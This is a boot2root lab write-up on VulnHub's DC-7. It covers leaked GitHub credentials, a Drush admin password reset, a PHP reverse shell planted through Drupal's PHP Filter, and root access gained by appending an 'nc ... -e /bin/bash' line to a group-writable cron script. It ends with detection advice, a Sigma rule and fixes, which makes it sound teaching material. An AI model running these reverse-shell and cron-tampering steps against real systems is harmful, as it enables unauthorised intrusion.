---
title: "DC-7: Drupal Drush Shell to Root via a www-data-Writable Cron Script"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1593.003, T1552.001, T1078, T1098, T1505.003, T1059.004, T1053.003]
tools: [netdiscover, Nmap, GitHub, SSH, Drush, netcat, msfvenom]
tags: [vulnhub, boot2root, drupal, osint, credential-reuse, cron, privilege-escalation]
---

# DC-7: Drupal Drush Shell to Root via a www-data-Writable Cron Script

## Objective

Fully compromise DC-7 (VulnHub) from my own Kali machine on a VirtualBox host-only network. The box says that brute forcing probably won't work and that you have to think "outside" the box.

## Environment

- Attacker: Kali Linux, 192.168.56.102 (VirtualBox host-only network)
- Target: DC-7 (VulnHub), 192.168.56.119, mapped to `dc7` in `/etc/hosts`

## What I did

1. Found the target with a netdiscover ARP scan, added `192.168.56.119 dc7` to `/etc/hosts` and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc7
   ```
   Two ports: 22 (OpenSSH 7.4p1) and 80 (Apache 2.4.25, Drupal 8).

2. The home page repeated the "outside the box" hint, and its footer credited `@DC7USER`. I took that as a pointer to look outside the web application.

3. The GitHub account `Dc7User` has a public repository, `staffdb`, with the PHP code for a staff database. Its `config.php` contains a database username (`dc7user`) and password in plain text.

4. The same username and password worked for SSH on the box, so no exploit was needed for the first login.

5. Basic enumeration as `dc7user`: the `mbox` file held mail from root's cron job, `/opt/scripts/backups.sh`. The two messages in my screenshot are 15 minutes apart. The script uses Drush (Drupal's command-line tool) to dump the site's database, archives the site and encrypts both files with GPG.

6. Drush's `user-password` command can reset any Drupal user's password without knowing the old one, as long as the account running it can read the site's settings. `dc7user` could:
   ```
   cd /var/www/html
   drush user-password admin --password=<new password>
   ```

7. Logged in to Drupal as `admin` with the new password. Drupal 8 no longer includes the **PHP Filter** module, so I downloaded release 8.x-1.0 from drupal.org, uploaded it through **Extend > Install new module** and enabled it. It lets a page run PHP code stored in its content.

8. Created a **Basic page** with the PHP text format and the pentestmonkey `php-reverse-shell.php` as its body, set to call back to my Kali machine on port 4444.

9. Caught the shell as `www-data`. For a second shell I generated a one-line netcat payload with msfvenom (`cmd/unix/reverse_netcat`) and ran it from the first one, connecting back on port 8888.

10. `ls -la /opt/scripts/backups.sh` showed `-rwxrwxr-x 1 root www-data`: root owns the script, but the `www-data` group can write to it. Appended a reverse shell:
    ```
    echo "nc 192.168.56.102 7777 -e /bin/bash" >> /opt/scripts/backups.sh
    ```

11. Started a listener and waited for the next cron run. Root's cron job ran the script and connected back:
    ```
    nc -nvlp 7777
    id
    uid=0(root) gid=0(root) groups=0(root)
    ```

12. Read `/root/theflag.txt`, the box's own congratulations message.

## What I found

- A public repository leaked an application password, and the same password worked for SSH. That turned open-source research into direct access.
- Any account that can run Drush against the site has full control of Drupal, so SSH access as `dc7user` was as good as a Drupal administrator login.
- A Drupal administrator can install PHP Filter and run code. This is authenticated RCE by design.
- `backups.sh` was writable by the web server's group while root's cron job ran it. One wrong file permission led straight from a web shell to root.

## How I found it

### Recon and the leaked credentials

1. netdiscover ARP scan of the host-only network

   ![netdiscover ARP scan of the host-only network](images/dc7/01.png)

2. The `dc7` entry in `/etc/hosts`

   ![The dc7 entry in /etc/hosts](images/dc7/02.png)

3. `nmap -A` against `dc7`: SSH and Apache with Drupal 8

   ![nmap -A against dc7: SSH and Apache with Drupal 8](images/dc7/03.png)

4. DC-7 home page with the hint and the `@DC7USER` credit

   ![DC-7 home page with the hint and the @DC7USER credit](images/dc7/04.png)

5. The public `staffdb` repository on GitHub

   ![The public staffdb repository on GitHub](images/dc7/05.png)

6. `config.php` with a username and password in plain text

   ![config.php with a username and password in plain text](images/dc7/06.png)

7. SSH login as `dc7user`

   ![SSH login as dc7user](images/dc7/07.png)

8. `dc7user`'s home directory

   ![dc7user's home directory](images/dc7/08.png)

9. Cron mail about `/opt/scripts/backups.sh`

   ![Cron mail about /opt/scripts/backups.sh](images/dc7/09.png)

### Drush password reset and code execution in Drupal

10. Contents of `backups.sh`

    ![Contents of backups.sh](images/dc7/10.png)

11. A DigitalOcean tutorial on resetting a password with Drush

    ![A DigitalOcean tutorial on resetting a password with Drush](images/dc7/11.png)

12. Resetting the Drupal `admin` password with Drush

    ![Resetting the Drupal admin password with Drush](images/dc7/12.png)

13. Logged in to Drupal as `admin`

    ![Logged in to Drupal as admin](images/dc7/13.png)

14. The Extend page with the "Install new module" button

    ![The Extend page with the "Install new module" button](images/dc7/14.png)

15. Downloading PHP Filter 8.x-1.0 from drupal.org

    ![Downloading PHP Filter 8.x-1.0 from drupal.org](images/dc7/15.png)

16. Uploading the module archive

    ![Uploading the module archive](images/dc7/16.png)

17. The module installed successfully

    ![The module installed successfully](images/dc7/17.png)

18. Ticking PHP Filter in the module list

    ![Ticking PHP Filter in the module list](images/dc7/18.png)

19. PHP Filter enabled

    ![PHP Filter enabled](images/dc7/19.png)

20. The Add content page

    ![The Add content page](images/dc7/20.png)

### Shell, escalation and root

21. Setting the address and port in `php-reverse-shell.php`

    ![Setting the address and port in php-reverse-shell.php](images/dc7/21.png)

22. Listener on port 4444

    ![Listener on port 4444](images/dc7/22.png)

23. Shell as `www-data`; `backups.sh` is writable by the `www-data` group

    ![Shell as www-data; backups.sh is writable by the www-data group](images/dc7/23.png)

24. Generating the netcat payload with msfvenom

    ![Generating the netcat payload with msfvenom](images/dc7/25.png)

25. Running a netcat payload from the first shell

    ![Running a netcat payload from the first shell](images/dc7/24.png)

26. Second shell: appending to `backups.sh`, then viewing `/etc/crontab`

    ![Second shell: appending to backups.sh, then viewing /etc/crontab](images/dc7/26.png)

27. Root shell from the cron job, and the flag

    ![Root shell from the cron job, and the flag](images/dc7/27.png)

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Reconnaissance | [T1593.003 Search Open Websites/Domains: Code Repositories](https://attack.mitre.org/techniques/T1593/003/) | Credentials found in a public GitHub repository |
| Credential Access | [T1552.001 Unsecured Credentials: Credentials In Files](https://attack.mitre.org/techniques/T1552/001/) | Plain-text password in `config.php` |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | SSH login with the leaked credentials |
| Privilege Escalation | [T1098 Account Manipulation](https://attack.mitre.org/techniques/T1098/) | Drupal `admin` password reset with Drush |
| Persistence | [T1505.003 Server Software Component: Web Shell](https://attack.mitre.org/techniques/T1505/003/) | PHP reverse shell stored in a Drupal page |
| Execution | [T1059.004 Command and Scripting Interpreter: Unix Shell](https://attack.mitre.org/techniques/T1059/004/) | Shells as `www-data` and root |
| Privilege Escalation | [T1053.003 Scheduled Task/Job: Cron](https://attack.mitre.org/techniques/T1053/003/) | Root cron job running a script that `www-data` could change |

## Detection

- **Leaked credentials:** the target can't log this. Secret scanning on the code repository, or a pre-commit hook, catches it before it is published.
- **First SSH login:** a successful `dc7user` login from an address that has never used that account.
- **Drush password reset:** `drush user-password` run by an account that doesn't normally administer the site, especially soon after an unusual login. Process logging with command lines records it.
- **PHP Filter:** a new module installed or enabled outside a planned change. Drupal's own log records module changes.
- **Reverse shell:** the web server process starting a shell or `nc`.
- **Writable cron script:** check that every script run by root's cron jobs is writable only by root. At runtime, watch for changes to those scripts by the web server account.

Example Sigma rule for the script change. The syntax has been checked with `sigma check`, but I haven't tested it against real logs.

```yaml
title: Cron Script Modified by a Web Server Account
id: c031d21e-ec65-423e-ae17-e3321b6bde4f
status: experimental
description: Detects a web server account writing to a cron location or to the folder of scripts that root's cron job runs.
tags:
    - attack.privilege-escalation
    - attack.t1053.003
logsource:
    category: file_event
    product: linux
detection:
    selection:
        TargetFilename|startswith:
            - '/opt/scripts/'
            - '/etc/cron'
            - '/var/spool/cron/'
        User:
            - 'www-data'
            - 'apache'
            - 'nginx'
    condition: selection
falsepositives:
    - Deployment jobs that run as the web server account (should be rare; allow-list them)
level: high
```

The rule depends on the user, not on the program that wrote the file. `/opt/scripts/` is specific to this box, so replace it with wherever your own cron scripts live. My change appended to an existing file, and some sensors only log new files, so this needs telemetry that records changes, such as an auditd watch or file-integrity monitoring.

## Fix/remediation

- Remove credentials from the repository and change them. Deleting the file isn't enough, because the old version stays in the Git history.
- Use a different password for each system, and SSH keys instead of passwords.
- Limit who can run Drush and who can read `settings.php`.
- Block module uploads through the web interface in production, and don't install PHP Filter.
- Make `backups.sh` owned by root and writable only by root (`chown root:root`, `chmod 755`), and check every other script that root's cron jobs run.

## Tools used

netdiscover, Nmap, a browser (GitHub and drupal.org), SSH, Drush, the pentestmonkey `php-reverse-shell.php`, netcat and msfvenom.

---

[← DC-6](lab-dc6.md) · [All EH practical exam prep labs](README.md) · [DC-8 →](lab-dc8.md)
